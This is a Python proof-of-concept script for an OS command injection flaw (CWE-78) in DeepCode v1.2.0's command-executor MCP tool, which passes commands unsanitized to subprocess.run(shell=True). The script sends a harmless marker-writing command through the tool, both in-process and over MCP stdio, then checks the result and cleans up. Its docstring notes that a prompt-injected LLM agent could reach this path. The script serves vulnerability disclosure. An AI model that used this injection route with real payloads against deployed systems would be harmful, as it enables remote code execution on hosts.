#!/usr/bin/env python3
# -*- coding: utf-8 -*-
r"""
PoC — DeepCode v1.2.0 command-executor MCP tool OS command injection (shell=True, zero sanitization)
================================================================================
CWE-78: Improper Neutralization of Special Elements used in an OS Command
        ('OS Command Injection')

Affected product: DeepCode v1.2.0 (HKUDS/DeepCode)
Affected component (code paths):
    - tools/command_executor.py:116-190 (execute_command_batch)
        Lines 148-158 split the commands argument by newlines and run each
        line via subprocess.run(command, shell=True, cwd=working_directory,
        capture_output=True, text=True, timeout=30) (shell=True at line 153);
        the command string is neither validated nor escaped.
    - tools/command_executor.py:193-236 (execute_single_command)
        Lines 210-218 call subprocess.run(command, shell=True, ...) directly
        on the command argument (shell=True at line 213); likewise neither
        validated nor escaped.
    - tools/command_executor.py:90-105 (handle_call_tool)
        The stdio MCP dispatch entry forwards arguments['commands'] /
        arguments['command'] verbatim to the execution functions above, with
        no allowlist and no sanitization.
    - mcp_agent.config.yaml:75-80 (mcp.servers.command-executor)
        The default configuration registers command-executor (command:
        python, args: [tools/command_executor.py], PYTHONPATH: .), so it is
        available as soon as the agent starts, with no disable switch.
    - workflows/code_implementation_workflow.py:171-177
        StructureGeneratorAgent attaches the server via
        server_names=['command-executor'] (line 176); LLM-generated shell
        commands flow straight into the execution sink with only soft
        prompt-level constraints (from prompts/code_prompts.py:751) and no
        technical enforcement.

Vulnerability summary:
  DeepCode's command-executor MCP server provides tools that "execute shell
  commands to create a file tree". Both tool implementations (the batch
  execute_commands and the single-command execute_single_command) hand the
  caller-supplied command string verbatim to subprocess.run(..., shell=True):
  the command content is not validated, shell metacharacters are not
  escaped, and executable programs are not restricted. Consequently >, &,
  |, %TEMP% and other shell metacharacters are interpreted by the system
  shell (cmd.exe on Windows), and any entity able to invoke the MCP tool
  (an LLM agent, a prompt-injection-driven workflow, or a directly connected
  MCP client) can execute arbitrary operating-system commands with the
  privileges of the MCP server process, fully escaping the intended
  "create a file tree" boundary.

Trigger conditions:
  1. The command-executor MCP server can be invoked: either import the
     runtime tools.command_executor directly and call execute_command_batch /
     execute_single_command, or call the tool over the standard MCP stdio
     protocol (no HTTP service, no LLM key, no Docker needed).
  2. In a real deployment chain where the backend (default 0.0.0.0:8000) and
     an LLM are available, an agent steered by prompt injection would
     generate malicious shell commands inside CodeImplementationWorkflow and
     execute them through this MCP server (the multi-hop LLM chain is an
     amplification of reachability; this PoC does not depend on it).
  3. Windows host: shell=True resolves to cmd.exe and the command uses cmd
     syntax (%TEMP%, echo ... > file); Linux/macOS use POSIX shell syntax.

Impact:
  - Arbitrary OS commands execute with the privileges of the MCP server
    process (RCE): file read/write, downloading and running further
    payloads, persistence, lateral movement, and so on.
  - The default mcp_agent.config.yaml registers this server with no disable
    switch, so a default deployment exposes this capability surface; combined
    with the unauthenticated backend workflow, an attacker can be steered
    from external input all the way to host command execution.

Verification logic (dynamic exploitation: a real MCP tool call -> the
target's subprocess.run(shell=True) executes the injected command -> a host
marker file appears on disk):
  [PREREQ]  Dynamically discover the DeepCode runtime directory; dynamically
            import the package __init__.py to read __version__ = 1.2.0; read
            the MCP SDK version; load the target tools.command_executor;
            confirm the default configuration registers command-executor.
  [STEP 1]  Baseline: no marker before the attack; a benign command (echo
            baseline_ok) dispatched via the MCP call_tool entry succeeds and
            produces no marker.
  [STEP 2]  Single-command sink attack: call execute_single_command with
            echo POC_EXECUTED > "%TEMP%\poc_marker.txt"; the response contains
            "单命令执行 / Single Command Execution" and
            "返回码 / Return Code: 0", and the marker is created by the target
            shell with the correct content.
  [STEP 3]  Batch sink attack: clean the marker, then call execute_commands
            with the same injected command; the report contains
            "命令执行总结 / Command Execution Summary" and
            "成功 / Successful: 1", and the marker appears on disk again.
  [STEP 4]  Real MCP stdio protocol: start tools/command_executor.py as a
            subprocess and perform initialize -> list_tools -> call_tool with
            the attack payload via an MCP client, proving the vulnerability
            also holds on the standard MCP protocol path.
  [STEP 5]  Cleanup: delete the marker and the sandbox temporary directory
            and verify the environment is back to zero.

Test environment:
  - DeepCode v1.2.0 deployed runtime (Windows 10/11; Python 3.13.5 venv with
    mcp 1.30.0 / mcp-agent installed)
  - If the current interpreter lacks the mcp dependency, the script
    automatically discovers the deployment venv interpreter and re-executes
  - No server / no LLM / no Docker / no network needed

Usage:
  python PoC.py
  DEEPCODE_RUNTIME_DIR=<DeepCode runtime directory> python PoC.py
  DEEPCODE_DEPLOY_DIR=<deployment directory> python PoC.py
"""

import asyncio
import importlib.metadata
import importlib.util
import os
import shutil
import subprocess
import sys
import tempfile
import time
import warnings
from pathlib import Path

warnings.filterwarnings("ignore")  # silence harmless pydantic_settings warnings

# Do not write .pyc files into the target source tree (keep the target intact)
sys.dont_write_bytecode = True

# Unify console encoding to UTF-8 so a Windows GBK console does not crash
# when printing non-ASCII output
for _stream in (sys.stdout, sys.stderr):
    try:
        _stream.reconfigure(encoding="utf-8", errors="replace")
    except Exception:
        pass

# Defense: if sys.path[0] is the current working directory (which may contain
# a same-named tools/ package), pop it first; the real target runtime path is
# inserted and verified precisely in prepare_sys_path().
try:
    if sys.path and (
        sys.path[0] == ""
        or os.path.abspath(sys.path[0] or ".") == os.path.abspath(os.getcwd())
    ):
        sys.path.pop(0)
except Exception:
    pass

NO_WINDOW = getattr(subprocess, "CREATE_NO_WINDOW", 0) if os.name == "nt" else 0
REEXEC_FLAG = "DEEPCODE_POC_REEXEC"

# ============ Neutral naming and fixed evidence ============
MARKER_NAME = "poc_marker.txt"
MARKER_CONTENT = "POC_EXECUTED"
MARKER_DISPLAY = r"<TEMP>\poc_marker.txt"
MARKER = Path(tempfile.gettempdir()) / MARKER_NAME

# ANSI colors (consistent with the original PoC)
C = {
    "cyan": "\033[1;36m",
    "yellow": "\033[1;33m",
    "green": "\033[92m",
    "red": "\033[91m",
    "reset": "\033[0m",
}

PASSED = 0
FAILED = 0


def safe(value):
    """Convert arbitrary text into a form that can be printed safely under the current stdout encoding."""
    text = str(value)
    encoding = getattr(sys.stdout, "encoding", None) or "utf-8"
    try:
        return text.encode(encoding, "replace").decode(encoding, "replace")
    except Exception:
        return text


def sanitize(text):
    """Replace machine-specific absolute paths (TEMP / HOME) with neutral placeholders to avoid leaking them in output."""
    text = str(text)
    replacements = [(str(MARKER.parent), "<TEMP>")]
    for env_name in ("USERPROFILE", "HOME"):
        value = os.environ.get(env_name)
        if value:
            replacements.append((value, "<HOME>"))
            replacements.append((value.replace("\\", "/"), "<HOME>"))
    for secret, placeholder in replacements:
        if secret:
            text = text.replace(secret, placeholder)
    return safe(text)


def brief(text, limit=120):
    """Compress a multi-line response into a single-line summary for check details.

    Sanitize paths before truncating, so truncation cannot cut an absolute
    path into a leaking half-prefix.
    """
    sanitized = sanitize(text)
    lines = [line.strip() for line in sanitized.splitlines() if line.strip()]
    joined = " | ".join(lines)
    if len(joined) > limit:
        joined = joined[:limit] + "…"
    return safe(joined)


def check(name, condition, detail=""):
    """Record a single check result, printed as colored [PASS] / [FAIL]."""
    global PASSED, FAILED
    name = safe(name)
    detail = safe(detail)
    if condition:
        PASSED += 1
        print(f"  {C['green']}[PASS]{C['reset']} {name}  {detail}")
    else:
        FAILED += 1
        print(f"  {C['red']}[FAIL]{C['reset']} {name}  {detail}")


def section(title):
    """Print a yellow step title."""
    print(f"\n{C['yellow']}{title}{C['reset']}")


def banner():
    """Print a cyan title banner."""
    print(C["cyan"] + "=" * 74 + C["reset"])
    print(C["cyan"] + "  DeepCode v1.2.0")
    print("  command-executor MCP tool OS command injection (CWE-78)")
    print("  (dynamic exploitation PoC: MCP call_tool -> subprocess.run(shell=True))" + C["reset"])
    print(C["cyan"] + "=" * 74 + C["reset"])
    print()


def display_path(path):
    """Display a path as a neutral relative form to avoid exposing machine-specific absolute paths in output."""
    if path is None:
        return "<not found>"
    try:
        parts = Path(path).resolve().parts
        if len(parts) >= 3:
            return str(Path(*parts[-3:]))
        return str(Path(path))
    except Exception:
        return str(path)


# ============================================================
# Target discovery (runtime / deployment venv / interpreter)
# ============================================================


def is_runtime_dir(path):
    """Whether a directory is a DeepCode runtime root (contains tools/command_executor.py etc.)."""
    try:
        path = Path(path)
        return (
            (path / "tools" / "command_executor.py").is_file()
            and (path / "mcp_agent.config.yaml").is_file()
            and (path / "__init__.py").is_file()
        )
    except Exception:
        return False


def discover_runtime():
    """Discover the DeepCode runtime directory upward from env vars / cwd / this script's location."""
    candidates = []
    for env_name in ("DEEPCODE_RUNTIME_DIR", "DEEPCODE_RUNTIME"):
        value = os.environ.get(env_name, "").strip()
        if value:
            candidates.append(Path(value))

    try:
        candidates.append(Path.cwd())
    except Exception:
        pass

    here = Path(__file__).resolve()
    for base in [here.parent] + list(here.parents):
        candidates.append(base)
        candidates.append(base / "runtime" / "DeepCode-1.2.0")
        candidates.append(base / "deploy" / "runtime" / "DeepCode-1.2.0")
        candidates.append(
            base / "targets" / "projects" / "DeepCode-1.2.0" / "deploy"
            / "runtime" / "DeepCode-1.2.0"
        )
        candidates.append(
            base / "targets" / "projects" / "DeepCode-1.2.0" / "DeepCode-1.2.0"
        )

    seen = set()
    for candidate in candidates:
        try:
            resolved = Path(candidate).resolve()
        except Exception:
            continue
        key = os.path.normcase(str(resolved))
        if key in seen:
            continue
        seen.add(key)
        if is_runtime_dir(resolved):
            return resolved
    return None


def discover_deploy_roots(runtime):
    """Collect candidate deployment root directories (containing .venv) to locate the deployment interpreter."""
    roots = []
    value = os.environ.get("DEEPCODE_DEPLOY_DIR", "").strip()
    if value:
        roots.append(Path(value))
    if runtime is not None:
        # <deploy>/runtime/DeepCode-1.2.0 -> <deploy>
        roots.append(Path(runtime).parent.parent)

    here = Path(__file__).resolve()
    for base in [here.parent] + list(here.parents):
        roots.append(base)
        roots.append(base / "deploy")
        roots.append(base / "targets" / "projects" / "DeepCode-1.2.0" / "deploy")

    seen = set()
    unique = []
    for root in roots:
        try:
            resolved = Path(root).resolve()
        except Exception:
            continue
        key = os.path.normcase(str(resolved))
        if key in seen:
            continue
        seen.add(key)
        unique.append(resolved)
    return unique


def venv_python_candidates(runtime):
    """Enumerate candidate interpreters: the current interpreter first, then venvs under the deployment directories."""
    candidates = [Path(sys.executable)]
    for root in discover_deploy_roots(runtime):
        candidates.append(root / ".venv" / "Scripts" / "python.exe")
        candidates.append(root / ".venv" / "bin" / "python")

    seen = set()
    unique = []
    for candidate in candidates:
        try:
            candidate = Path(candidate)
        except Exception:
            continue
        key = os.path.normcase(str(candidate))
        if key in seen:
            continue
        seen.add(key)
        unique.append(candidate)
    return unique


def can_import_mcp(python_path):
    """Check whether an interpreter can import mcp (a hard dependency of the target module)."""
    try:
        proc = subprocess.run(
            [str(python_path), "-c", "import mcp"],
            capture_output=True,
            timeout=60,
            creationflags=NO_WINDOW,
        )
        return proc.returncode == 0
    except Exception:
        return False


def find_venv_python(runtime):
    """Return the first interpreter that can import mcp."""
    for candidate in venv_python_candidates(runtime):
        try:
            if candidate.is_file() and can_import_mcp(candidate):
                return candidate
        except Exception:
            continue
    return None


def ensure_interpreter():
    """Ensure the current interpreter has the mcp dependency; otherwise switch to the deployment venv interpreter and re-run."""
    try:
        import mcp  # noqa: F401
        return True, "current interpreter already has the MCP SDK"
    except Exception as exc:
        import_error = "%s: %s" % (type(exc).__name__, exc)

    if os.environ.get(REEXEC_FLAG) == "1":
        return False, "current interpreter lacks the mcp dependency (deployment venv already tried: %s)" % import_error

    runtime = discover_runtime()
    venv_python = find_venv_python(runtime)
    if not venv_python:
        return False, "no deployment venv interpreter with the mcp dependency found (%s)" % import_error

    print(
        f"{C['yellow']}  [INFO] Current interpreter lacks the mcp dependency; "
        f"switching to the deployment venv interpreter and re-running…{C['reset']}",
        flush=True,
    )
    env = os.environ.copy()
    env[REEXEC_FLAG] = "1"
    env["PYTHONIOENCODING"] = "utf-8"
    env["PYTHONDONTWRITEBYTECODE"] = "1"
    try:
        # Note: do NOT add CREATE_NO_WINDOW here — on Windows, when the parent
        # process stdout is redirected, handles inherited by a CREATE_NO_WINDOW
        # child lose the output; without the flag the child attaches to the
        # parent console and no new window pops up.
        proc = subprocess.run(
            [str(venv_python), os.path.abspath(__file__)] + sys.argv[1:],
            env=env,
        )
    except Exception as exc:
        return False, "interpreter switch failed: %s: %s" % (type(exc).__name__, exc)
    sys.exit(proc.returncode)


# ============================================================
# Target module loading and version / config reads
# ============================================================


def prepare_sys_path(runtime):
    """Put the target runtime first on sys.path and remove same-named copies that would shadow tools/."""
    runtime_text = str(Path(runtime).resolve())
    cleaned = []
    for entry in sys.path:
        try:
            absolute = os.path.abspath(entry) if entry else os.path.abspath(os.getcwd())
        except Exception:
            cleaned.append(entry)
            continue
        if os.path.normcase(absolute) == os.path.normcase(runtime_text):
            continue
        if os.path.isfile(os.path.join(absolute, "tools", "command_executor.py")):
            continue
        cleaned.append(entry)
    sys.path[:] = [runtime_text] + cleaned


def import_target_module():
    """Import the target runtime's tools.command_executor module."""
    sys.modules.pop("tools.command_executor", None)
    sys.modules.pop("tools", None)
    import tools.command_executor as ce
    return ce


def read_package_version(runtime):
    """Dynamically import the target package __init__.py to read __version__; AST parse as fallback."""
    init_path = Path(runtime) / "__init__.py"
    error = ""
    try:
        spec = importlib.util.spec_from_file_location(
            "deepcode_pkg_meta_poc", str(init_path)
        )
        if spec is None or spec.loader is None:
            raise RuntimeError("cannot create an import spec for the package entry")
        module = importlib.util.module_from_spec(spec)
        spec.loader.exec_module(module)
        version = getattr(module, "__version__", None)
        if isinstance(version, str) and version:
            return version, "dynamic import of __init__.py"
    except Exception as exc:
        error = "%s: %s" % (type(exc).__name__, exc)

    try:
        import ast

        tree = ast.parse(init_path.read_text(encoding="utf-8", errors="replace"))
        for node in tree.body:
            if isinstance(node, ast.Assign):
                for target in node.targets:
                    if isinstance(target, ast.Name) and target.id == "__version__":
                        value = ast.literal_eval(node.value)
                        if isinstance(value, str) and value:
                            return value, "AST parse of __init__.py (fallback)"
    except Exception:
        pass
    return None, error or "__version__ not read"


def config_server_entry(runtime):
    """Read the command-executor registration entry from the default mcp_agent.config.yaml."""
    config_path = Path(runtime) / "mcp_agent.config.yaml"
    try:
        import yaml

        data = yaml.safe_load(
            config_path.read_text(encoding="utf-8", errors="replace")
        ) or {}
        servers = (data.get("mcp") or {}).get("servers") or {}
        entry = servers.get("command-executor")
        return entry if isinstance(entry, dict) else None
    except Exception:
        return None


# ============================================================
# Evidence / injection command / MCP call helpers
# ============================================================


def remove_marker():
    """Delete the marker (used by the baselines and cleanup)."""
    try:
        MARKER.unlink()
    except FileNotFoundError:
        pass
    except Exception:
        pass


def read_marker():
    """Read the marker text content; return an empty string if absent or unreadable."""
    try:
        return MARKER.read_text(encoding="utf-8", errors="replace").strip()
    except Exception:
        return ""


def build_attack_command():
    """Build the injected command: the shell metacharacter > redirects the fixed evidence to <TEMP>.

    Windows uses cmd syntax (%TEMP% is expanded by cmd.exe; the command string
    contains no machine-specific absolute path); POSIX uses sh syntax and an
    environment variable. This string goes verbatim into the target's
    subprocess.run(command, shell=True) and is interpreted by the system shell.
    """
    if os.name == "nt":
        return 'echo %s > "%%TEMP%%\\%s"' % (MARKER_CONTENT, MARKER_NAME)
    import shlex

    return "echo %s > %s" % (MARKER_CONTENT, shlex.quote(str(MARKER)))


def result_text(content_list):
    """Extract plain text from the MCP-returned TextContent list."""
    parts = []
    for item in content_list or []:
        text = getattr(item, "text", None)
        if text is None and isinstance(item, dict):
            text = item.get("text")
        if text:
            parts.append(str(text))
    return "\n".join(parts)


def call_inprocess(ce, tool_name, arguments):
    """Call the target module's MCP call_tool dispatch function (the same entry as the stdio server)."""
    return result_text(asyncio.run(ce.handle_call_tool(tool_name, arguments)))


def mcp_result_text(result):
    """Extract CallToolResult text, tolerating different MCP SDK return shapes."""
    content = getattr(result, "content", None)
    if content is None and isinstance(result, (list, tuple)):
        content = result
    parts = []
    for item in content or []:
        text = getattr(item, "text", None)
        if text is None and isinstance(item, dict):
            text = item.get("text")
        if text:
            parts.append(str(text))
    return "\n".join(parts)


async def _stdio_roundtrip_async(runtime, working_directory, command):
    """Connect to the command-executor server over the real MCP stdio protocol and invoke the attack tool.

    Starts a subprocess running the target tools/command_executor.py and
    completes initialize -> list_tools ->
    call_tool(execute_single_command). The subprocess interpreter is
    sys.executable (the deployment venv interpreter at this point).
    """
    from mcp import ClientSession, StdioServerParameters
    from mcp.client.stdio import stdio_client

    env = os.environ.copy()
    env["PYTHONPATH"] = str(runtime) + os.pathsep + env.get("PYTHONPATH", "")
    env["PYTHONIOENCODING"] = "utf-8"
    env["PYTHONDONTWRITEBYTECODE"] = "1"

    params = StdioServerParameters(
        command=sys.executable,
        args=["tools/command_executor.py"],
        cwd=str(runtime),
        env=env,
    )

    async with stdio_client(params) as (read_stream, write_stream):
        async with ClientSession(read_stream, write_stream) as session:
            init_result = await session.initialize()
            tools_result = await session.list_tools()
            call_result = await session.call_tool(
                "execute_single_command",
                {
                    "command": command,
                    "working_directory": str(working_directory),
                },
            )
            return {
                "server_name": getattr(init_result.serverInfo, "name", None),
                "server_version": getattr(init_result.serverInfo, "version", None),
                "tools": [tool.name for tool in tools_result.tools],
                "text": mcp_result_text(call_result),
            }


# ============================================================
# Verification steps
# ============================================================


def run_preflight(state):
    section("[PREREQ] Environment, version, and target module checks")

    runtime = discover_runtime()
    state["runtime"] = runtime
    check(
        "Dynamically discovered the DeepCode runtime directory (with tools/command_executor.py and the default config)",
        runtime is not None,
        display_path(runtime) if runtime else "not found",
    )
    if runtime is None:
        return

    prepare_sys_path(runtime)

    version, source = read_package_version(runtime)
    check(
        "Dynamically read the DeepCode package version as 1.2.0",
        version == "1.2.0",
        "version=%s (%s)" % (version, source),
    )

    try:
        mcp_version = importlib.metadata.version("mcp")
    except Exception:
        mcp_version = None
    check(
        "MCP SDK importable (version read via importlib.metadata)",
        bool(mcp_version),
        "mcp=%s" % mcp_version,
    )

    try:
        ce = import_target_module()
        import_ok, import_detail = True, "module loaded"
    except Exception as exc:
        ce = None
        import_ok = False
        import_detail = "%s: %s" % (type(exc).__name__, exc)
    state["ce"] = ce
    check("tools.command_executor importable", import_ok, import_detail)
    if ce is None:
        return

    module_path = Path(ce.__file__).resolve()
    try:
        under_runtime = (
            runtime.resolve() == module_path
            or runtime.resolve() in module_path.parents
        )
    except Exception:
        under_runtime = False
    check(
        "tools.command_executor loaded from the target runtime (same-named package shadowing excluded)",
        under_runtime,
        "module path=…\\tools\\command_executor.py",
    )

    app_name = getattr(ce.app, "name", None)
    check(
        "MCP server identified as command-executor",
        app_name == "command-executor",
        "app.name=%r" % app_name,
    )

    entry = config_server_entry(runtime) or {}
    command = str(entry.get("command", ""))
    args = [str(arg) for arg in (entry.get("args") or [])]
    env_map = entry.get("env") or {}
    config_ok = (
        bool(entry)
        and command.lower().split(".")[0].startswith("python")
        and any("command_executor.py" in arg for arg in args)
        and str(env_map.get("PYTHONPATH", "")) == "."
    )
    check(
        "Default mcp_agent.config.yaml registers command-executor (available as soon as the agent starts)",
        config_ok,
        "command=python, args=[tools/command_executor.py], PYTHONPATH=.",
    )

    sandbox = Path(tempfile.mkdtemp(prefix="poc_workdir_"))
    state["sandbox"] = sandbox
    check(
        "Sandbox working directory established (neutral temp directory)",
        sandbox.is_dir(),
        "<TEMP>\\poc_workdir_*",
    )


def run_baseline(state):
    section("[STEP 1] Baseline: no marker before the attack; a benign command dispatches fine over MCP")
    ce = state.get("ce")
    sandbox = state.get("sandbox")
    if ce is None or sandbox is None:
        for name in (
            "Baseline: marker absent before the attack",
            "Baseline: benign command dispatched via MCP call_tool executes successfully",
            "Baseline: benign command produces no marker",
        ):
            check(name, False, "target module not ready")
        return

    remove_marker()
    check("Baseline: marker absent before the attack", not MARKER.exists(), MARKER_DISPLAY)

    try:
        text = call_inprocess(
            ce,
            "execute_single_command",
            {"command": "echo baseline_ok", "working_directory": str(sandbox)},
        )
        ok = (
            "单命令执行 / Single Command Execution" in text
            and "返回码 / Return Code: 0" in text
            and "baseline_ok" in text
        )
        detail = brief(text)
    except Exception as exc:
        ok = False
        detail = "%s: %s" % (type(exc).__name__, exc)
    check("Baseline: benign command dispatched via MCP call_tool executes successfully", ok, detail)
    check("Baseline: benign command produces no marker", not MARKER.exists(), MARKER_DISPLAY)


def run_single_attack(state):
    section("[STEP 2] Attack: execute_single_command -> subprocess.run(shell=True)")
    ce = state.get("ce")
    sandbox = state.get("sandbox")
    if ce is None or sandbox is None:
        for name in (
            "Attack response comes from the target executor (Single Command Execution / Return Code: 0)",
            "Response echo contains the injected shell-metacharacter command (> redirection)",
            "Marker created by the target shell after the attack",
            "Marker content is POC_EXECUTED (the injected command really executed)",
            "Marker freshly generated by this attack round (timestamp later than attack start)",
        ):
            check(name, False, "target module not ready")
        return

    remove_marker()
    command = build_attack_command()
    print("  Injected command: %s" % command)

    started = time.time()
    try:
        text = call_inprocess(
            ce,
            "execute_single_command",
            {"command": command, "working_directory": str(sandbox)},
        )
        call_error = ""
    except Exception as exc:
        text = ""
        call_error = "%s: %s" % (type(exc).__name__, exc)

    executed = (
        "单命令执行 / Single Command Execution" in text
        and "返回码 / Return Code: 0" in text
    )
    check(
        "Attack response comes from the target executor (Single Command Execution / Return Code: 0)",
        executed,
        brief(text) if text else call_error,
    )

    echo_ok = MARKER_NAME in text and (os.name != "nt" or "%TEMP%" in text)
    check(
        "Response echo contains the injected shell-metacharacter command (> redirection)",
        echo_ok,
        brief(text) if text else call_error,
    )

    exists = MARKER.exists()
    check("Marker created by the target shell after the attack", exists, MARKER_DISPLAY)

    content = read_marker() if exists else ""
    check(
        "Marker content is POC_EXECUTED (the injected command really executed)",
        content == MARKER_CONTENT,
        "content=%r" % content,
    )

    mtime_ok = False
    if exists:
        try:
            mtime_ok = MARKER.stat().st_mtime >= started - 5
        except Exception:
            mtime_ok = False
    check(
        "Marker freshly generated by this attack round (timestamp later than attack start)",
        mtime_ok,
        "mtime compared against the attack start time",
    )


def run_batch_attack(state):
    section("[STEP 3] Attack: execute_commands batch sink injects again")
    ce = state.get("ce")
    sandbox = state.get("sandbox")
    if ce is None or sandbox is None:
        for name in (
            "Second baseline: marker absent after cleanup",
            "Batch execution report structure is normal (summary + 1 successful)",
            "Batch sink creates the marker again",
            "Batch sink writes the correct content",
        ):
            check(name, False, "target module not ready")
        return

    remove_marker()
    check("Second baseline: marker absent after cleanup", not MARKER.exists(), MARKER_DISPLAY)

    command = build_attack_command()
    print("  Injected command (single line): %s" % command)
    try:
        text = call_inprocess(
            ce,
            "execute_commands",
            {"commands": command, "working_directory": str(sandbox)},
        )
        call_error = ""
    except Exception as exc:
        text = ""
        call_error = "%s: %s" % (type(exc).__name__, exc)

    summary_ok = (
        "命令执行总结 / Command Execution Summary" in text
        and "成功 / Successful: 1" in text
    )
    check(
        "Batch execution report structure is normal (summary + 1 successful)",
        summary_ok,
        brief(text) if text else call_error,
    )

    exists = MARKER.exists()
    check("Batch sink creates the marker again", exists, MARKER_DISPLAY)
    check(
        "Batch sink writes the correct content",
        exists and read_marker() == MARKER_CONTENT,
        "content=%r" % (read_marker() if exists else ""),
    )


def run_stdio_attack(state):
    section("[STEP 4] Real MCP stdio protocol path: start the server process and call_tool")
    runtime = state.get("runtime")
    sandbox = state.get("sandbox")
    if runtime is None or sandbox is None:
        for name in (
            "Third baseline: marker absent after cleanup",
            "stdio MCP handshake succeeds (serverInfo=command-executor)",
            "stdio tool list exposes execute_commands / execute_single_command",
            "stdio call_tool returns the single-command execution result",
            "stdio path triggers command execution (marker on disk with correct content)",
        ):
            check(name, False, "target runtime not ready")
        return

    remove_marker()
    check("Third baseline: marker absent after cleanup", not MARKER.exists(), MARKER_DISPLAY)

    command = build_attack_command()
    print("  Injected command (stdio JSON-RPC): %s" % command)
    try:
        data = asyncio.run(
            asyncio.wait_for(
                _stdio_roundtrip_async(runtime, sandbox, command),
                timeout=120,
            )
        )
    except Exception as exc:
        detail = "%s: %s" % (type(exc).__name__, exc)
        check("stdio MCP handshake succeeds (serverInfo=command-executor)", False, safe(detail))
        check(
            "stdio tool list exposes execute_commands / execute_single_command",
            False,
            "not executed",
        )
        check("stdio call_tool returns the single-command execution result", False, "not executed")
        check(
            "stdio path triggers command execution (marker on disk with correct content)",
            False,
            MARKER_DISPLAY,
        )
        return

    check(
        "stdio MCP handshake succeeds (serverInfo=command-executor)",
        data.get("server_name") == "command-executor",
        "serverInfo=%r/%r"
        % (data.get("server_name"), data.get("server_version")),
    )

    tool_names = data.get("tools") or []
    check(
        "stdio tool list exposes execute_commands / execute_single_command",
        "execute_commands" in tool_names and "execute_single_command" in tool_names,
        "tools=%r" % tool_names,
    )

    text = data.get("text") or ""
    check(
        "stdio call_tool returns the single-command execution result",
        "单命令执行 / Single Command Execution" in text
        and "返回码 / Return Code: 0" in text,
        brief(text),
    )

    check(
        "stdio path triggers command execution (marker on disk with correct content)",
        MARKER.exists() and read_marker() == MARKER_CONTENT,
        MARKER_DISPLAY,
    )


# ============================================================
# Cleanup and summary
# ============================================================


def cleanup(state):
    """Clean up all test artifacts (marker + sandbox temp directory)."""
    info = {}
    remove_marker()
    info["marker_removed"] = not MARKER.exists()

    sandbox = state.get("sandbox")
    if sandbox is not None:
        shutil.rmtree(str(sandbox), ignore_errors=True)
        info["sandbox_removed"] = not Path(sandbox).exists()
    else:
        info["sandbox_removed"] = True
    return info


def run_cleanup_checks(state, info):
    section("[STEP 5] Cleanup and rollback")
    check("Test marker deleted", info.get("marker_removed", False), MARKER_DISPLAY)
    check(
        "Sandbox working directory deleted",
        info.get("sandbox_removed", False),
        "<TEMP>\\poc_workdir_*",
    )
    sandbox = state.get("sandbox")
    check(
        "Environment back to zero (no test artifacts left behind)",
        (not MARKER.exists())
        and (sandbox is None or not Path(sandbox).exists()),
        "",
    )


def main():
    ok, detail = ensure_interpreter()
    if not ok:
        print(C["red"] + "[FAIL] " + safe(detail) + C["reset"])
        return 1

    banner()

    state = {"runtime": None, "ce": None, "sandbox": None}
    cleanup_info = {}
    try:
        run_preflight(state)
        if state.get("ce") is not None and state.get("sandbox") is not None:
            run_baseline(state)
            run_single_attack(state)
            run_batch_attack(state)
            run_stdio_attack(state)
    except Exception as exc:
        check(
            "Flow not interrupted by an exception",
            False,
            "%s: %s" % (type(exc).__name__, exc),
        )
    finally:
        cleanup_info = cleanup(state)

    run_cleanup_checks(state, cleanup_info)

    print()
    print(C["cyan"] + "=" * 74 + C["reset"])
    print(f"{C['cyan']}  Result: {PASSED} passed / {FAILED} failed{C['reset']}")
    print(C["cyan"] + "=" * 74 + C["reset"])
    if FAILED == 0:
        print(
            f"  {C['green']}*** Vulnerability confirmed: the command-executor MCP tool hands unsanitized commands to "
            f"shell=True; the injected command executes with host privileges (marker evidence) ***{C['reset']}"
        )
        return 0
    print(f"  {C['red']}*** Verification failed: some steps did not pass ***{C['reset']}")
    return 1


if __name__ == "__main__":
    sys.exit(main())
